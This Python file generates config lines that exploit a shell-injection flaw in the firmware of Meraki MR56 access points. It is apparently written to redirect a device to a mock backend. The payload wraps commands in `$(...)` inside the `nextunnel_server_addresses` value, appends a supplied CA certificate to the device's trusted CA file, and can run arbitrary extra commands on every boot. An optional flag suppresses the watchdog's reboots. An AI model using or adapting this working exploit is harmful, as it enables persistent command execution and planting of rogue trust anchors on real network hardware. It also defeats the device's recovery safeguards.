#!/usr/bin/env python3
"""Payload generators for config-based command execution on the MR56."""

import base64
from typing import List, Optional


def make_inject_cert_lines(ca_pem: str, grpc_addr: str,
                                grpc_name: str, backend_ipv6: str,
                                extra_commands: Optional[List[str]] = None,
                                inject_ca: bool = True,
                                anti_reboot: bool = False) -> List[str]:
    """Return extra config lines that make the AP auto-patch itself.

    Uses the `nextunnel_server_addresses` shell-injection path discovered for
    MR56 axe-29: `brain` builds the `start_nextunnel_client` command line by
    concatenating the value of `nextunnel_server_addresses` without quoting,
    then executes it via `system()`. By wrapping a CA-append script inside
    `$(... ; echo <addr>)` we get the mock CA appended before nextunnel starts.

    ca_pem is the CA certificate content (PEM) the AP appends to
    /etc/ssl/meraki-ca.crt (idempotent, guarded by a marker comment).
    grpc_addr/grpc_name/backend_ipv6 steer the AP's nextunnel client.

    Result is re-executed on every boot because `/storage/config` persists and
    brain reapplies it.

    anti_reboot additionally creates /tmp/reboot_dangerous: while that file is
    non-empty, meraki_watchdog logs "NOT REBOOTING despite problem ..."
    instead of rebooting (e.g. after 8h without nextunnel).
    """
    ca_b64 = base64.b64encode(ca_pem.strip().encode("utf-8")).decode("ascii")

    commands = list(extra_commands or [])
    if anti_reboot:
        commands.append("echo 1 > /tmp/reboot_dangerous")

    if inject_ca:
        shell = (
            f'echo "{ca_b64}" | base64 -d > /tmp/mock-ca.crt; '
            'if ! grep -q "# Meraki Mock CA" /etc/ssl/meraki-ca.crt 2>/dev/null; then '
            'cat /tmp/mock-ca.crt >> /etc/ssl/meraki-ca.crt; '
            'printf "\\n# Meraki Mock CA\\n" >> /etc/ssl/meraki-ca.crt; '
            'fi'
        )
        if commands:
            shell += "; " + "; ".join(commands)
        shell += f"; echo {grpc_addr}"
    else:
        # No CA injection; just echo the gRPC address so nextunnel starts
        shell = f"echo {grpc_addr}"
        if commands:
            shell = "; ".join(commands) + "; " + shell

    # NOTE: nextunnel_backend_name is mandatory. The client verifies the
    # server cert with X509_check_host against --backend-name; brain always
    # appends the option, and an empty value makes the shell swallow the next
    # token. grpc_name must therefore match a SAN in the mock server cert.
    # backend_ipv6 only needs to be syntactically valid for the same reason.
    return [
        "nextunnel_enabled true",
        f"nextunnel_server_addresses $({shell})",
        f"nextunnel_server_names {grpc_name}",
        f"nextunnel_backend_name {grpc_name}",
        f"nextunnel_backend_ipv6 {backend_ipv6}",
    ]
